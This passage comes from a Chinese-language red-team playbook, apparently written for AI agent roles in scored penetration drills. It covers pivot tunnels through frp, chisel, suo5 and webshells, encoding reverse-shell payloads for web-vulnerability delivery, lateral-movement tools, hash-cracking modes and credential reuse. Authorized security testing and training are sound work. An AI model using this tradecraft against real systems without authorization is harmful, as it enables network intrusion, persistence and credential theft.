> **裁决**：上表两条的高线程档位来自隧道场景的旧资料，**与连接预算铁律冲突**（单进程线程 ≤16、同一目标 ≤16、全部进程合计 ≤100、每秒新建 ≤200）；实操一律按铁律取值，高线程数字仅作史料保留。
| 8 | 隧道并发总原则 | 隧道内并发取直连的 **1/3~1/5**，超时取 **3~5 s**（隧道是单通道复用） |
| 9 | 综合扫描器内置端口数 | 约 150 个常用端口；Web 优先串 `80,443,8080,8000,8888,9000,7001,9090`；未授权串 `6379,27017,9200,11211,2181`（digest/a2b:1326） |
| 10 | 高性能引擎指纹库 | 主文件 4.3 MB / 自带 3138 条指纹（digest/a2b:1323） |
| 11 | 隧道端口选择 | 落地机放行段常见为 9000-9999；避开既往占用端口（实测占用含 9001/9007/9009 等）；载荷分发常用 9100（digest/a2b:1197、:1327） |
| 12 | 落地机端口可达判据 | **本机 `nc -z` 不可用**（网关对任意端口回 SYN-ACK）；须由目标或外部节点验证（digest/a2b:1328） |
| 13 | 认证要求 | 隧道服务端**必须**开认证（chisel `--auth` / frp `auth.token`），token 每次演练新生成（digest/a1:450） |
| 14 | 反向连接方向 | frps 在我方 / frpc 在目标；chisel `server` 在我方 / `client R:socks` 在目标；`ssh -R` 由**目标**发起（digest/a1:361-363、:448） |
| 15 | 提权判据（两档） | 最高档回显为 `uid=0(root)` / `nt authority\system`；普通用户与管理员是两档（digest/a2b:751） |
| 16 | 横向噪声排序（低→高） | `atexec` < `wmiexec` < `smbexec` < `psexec`（digest/a2c:287） |
| 17 | 离线破解模式号 | AS-REP `-m 18200`；Kerberoast `-m 13100`；NTLM `-m 1000`（digest/a2c:281、:289） |
| 18 | 凭据复用优先级 | 现成凭据 → 本地管理员口令复用 → 域账号 → 哈希 PtH → 才考虑爆破（digest/a2c:290） |
| 19 | 网段扩散停止条件 | 没有新网段 **且** 没有新存活 **且** 没有新凭据（digest/b1:298） |
| 20 | 数据成果判据 | 必须写出**实际条数**；无条数不算数据成果（digest/a2c:283） |
| 21 | 只有凭据不算账号 | 必须实测登录/交互成功才算拿到账号权限（digest/a2b:750） |
| 22 | 合法阶段枚举 | 隧道步骤阶段只能填 `boundary`；`boundary-logical` 一类是得分点 code，不是阶段（digest/a1:586） |
| 23 | 反连 payload 编码 | 经 Web 漏洞投递时整条 URL 编码，否则 `&` `>` 被截断（digest/a2b:1207） |
| 24 | 长任务落库节奏 | 执行角色存活窗口很短（实测 5–10 分钟量级被强制掐断），**前 5 分钟必须产出第一批落库**（digest/a2b:1300-1301） |

---

## 状态机与字段 schema

### 隧道状态机

```
planned ──起监听──▶ listening ──目标侧接入──▶ handshake ──实测访问内网目标──▶ verified
   │                    │                        │                              │
   │                    │                        │                       间歇性超时
   │                    └───失败/被占端口─────────┴──▶ failed              ▼
   └── 放弃                                                    degraded ──▶ down ──▶ closed
```

- **只有 `verified` 才算"打通"**（判据 #1）。
- `listening` 阶段就汇报为"已建立"是本技能最常见的自欺。
- `closed` 与 `down` 的区别：`closed` = 我方主动清理；`down` = 意外失效（被删/被杀/网络断）。两者都必须写原因，避免后续角色踩到死隧道。

### `entry_kind` 四值（隧道台账必填字段）

| 值 | 目标侧那一端是什么 | 是否跨越目标边界 |
|---|---|---|
| `target-outbound` | 目标主动连出到我方（目标上跑 frpc / chisel client；目标反弹 shell 到我方落地机） | **是** |
| `target-http` | 经目标 WebShell 的 HTTP 通道（suo5 / Neo-ReGeorg / reGeorg） | **是** |
| `target-agent` | 经目标已控进程/会话转发（目标发起的 `ssh -R`、经已控 agent 的回连通道） | **是** |
| `self-only` | 只在自己 VPS / 自建服务器上开的 socks5 / frp 服务端 / 代理，目标侧无参与 | **否**（不算隧道、不算突破） |

**红线**：`self-only` 只能当地基，不能当成果；`entry_kind` 为空只能标"待确认"。

### 隧道台账字段（落库必备）

`listen`（本地可用的 `host:port`）/ `kind`（suo5|chisel|frp|ssh-r|regeorg|other）/ `entry`（WebShell URL 或目标侧命令）/ `entry_kind` / `reach`（**实测出来的可达网段**）/ `command`（服务端与客户端两段命令原文）/ `status`（active|down|closed）/ `webshell_ref`（由哪个马建立）/ `note`。

### 网段扩散状态机

```
discovered ──▶ probed(有存活) ──▶ fingerprinted ──▶ enumerated(服务/凭据) ──▶ controlled(拿到权限) ──▶ exhausted
```

- 每个网段都要走完整条链；**只要还有 `discovered` 未 `exhausted` 的段，整体就没收口**。
- 全局停止条件 = 所有段 `exhausted` **且** 没有新网段 **且** 没有新存活 **且** 没有新凭据。
- `exhausted` 必须写清"为什么不可能再有"（例如：全段存活清单已稳定、指纹重复、无可用凭据、隧道已验证可达）。

---

## 矛盾与过时

1. **「suo5 是唯一通道」 vs 「三选一」**：旧资料里有"打进内网的标准通道只有 suo5 这一条"的绝对化表述，也有"suo5 / chisel / frp 三选一"的并列表述，两者互斥。
   **裁决**：按**出网条件选型**——有 WebShell 走 suo5；只有命令执行走 chisel；需要长期稳定并把端口交给操作者走 frp。suo5 是**首选**，不是**唯一**（出处：digest/a1-redteam-small.md:587）。
2. **隧道步骤的阶段值**：早期写法把阶段填成 `boundary-logical`，而该值其实是**得分点 code**，不是阶段；填错的后果是这一步不落到任何阶段。
   **裁决**：阶段填 `boundary`，得分点单独记（出处：digest/a1-redteam-small.md:586）。
3. **落地机地址**：历史资料里出现过多台具体 VPS 地址，其中至少一台已停用（另一台为替代）。**本技能一律用占位 `[VPS_IP]`**；引旧文档开工前必须重新验证落地机可达（`ssh ... 'echo ok'`）与端口放行。
4. **VPS 私钥路径两套**：历史资料里同一件"落地机私钥"有两条不同路径。**统一用 `[KEY]` 占位**，不写具体路径。
5. **扫描器版本号不一致**：同一扫描器在"文档版本"与"实际装机版本"两处记载不同；**以实测 `--version` 输出为准**，不要照抄文档。
6. **`nmap -T4` 与限速纪律冲突**：部分旧资料写 `nmap -sS -p- --min-rate 1000 -T4`，与限速纪律（`-T2 --min-rate 300`、禁无上限 `-p-`）直接冲突。
   **裁决**：一律按限速版执行（出处：digest/a1-redteam-small.md:585）。
7. **"本机能直连时不必用落地机"**：这条与"所有内网流量都走隧道"并不冲突——前者说的是**反弹 Shell 的接收端**可以就地监听，后者说的是**内网扫描的出口**必须走隧道。两者适用范围不同，别混用。
8. **过时口径（已确认失效，不要再试）**：早期资料里"用本机 `nc -z` 判断落地机端口可达"已证伪；"chisel 反向 socks 用等待 EOF 的探针"已证伪；"在跳板机上直接跑全端口 SYN 扫"已被真实事故否决。
9. **隧道场景高线程档（`-t 50/100/200~1000`） vs 连接预算铁律**：早期资料按"内网直连 vs 经隧道"给了一套高线程档位并写成"正确做法"；但连接预算铁律要求**单进程线程 ≤16、同一目标 ≤16、全部进程合计 ≤100**，两者直接冲突，且同一批数字在 `recon-grammar`（坑 6）与 `recon-pipeline`（矛盾第 3 条）里**已被判为"写在连接预算纪律之前、全部超预算"**。
   **裁决**：以**连接预算铁律**为准（用户明令固化，血案为整机连接表打满导致断网），实操一律 `-t ≤16`；高线程数字仅作史料保留（本技能流程步骤与判据表内相应位置已加"超预算，实操 ≤16"标注）。

---

## 相关技能

- **Web 打点与 getshell（怎么拿到那台主机）** → `web-exploit-playbook`（漏洞类打法与穷尽判据）。
- **记分口径、证据分级、报告四要素** → `scoring-and-evidence`（本技能只讲"怎么拿到"，不讲"记几分、算不算数"）。
- **资源池与出口选择**（代理池、出口矩阵、测量纪律） → `resource-pool-operations`、`ops-discipline`。
- **入口维持**（加密马生成与上传） → 现场对应的 WebShell 工具技能。
- **凭据爆破与离线破解的限流细节** → 凭据攻击类技能（本技能只给"复用优先"的顺序）。
- **情报/知识库**（Nday 模板与已有 POC 先查再打） → `intel-sources`。
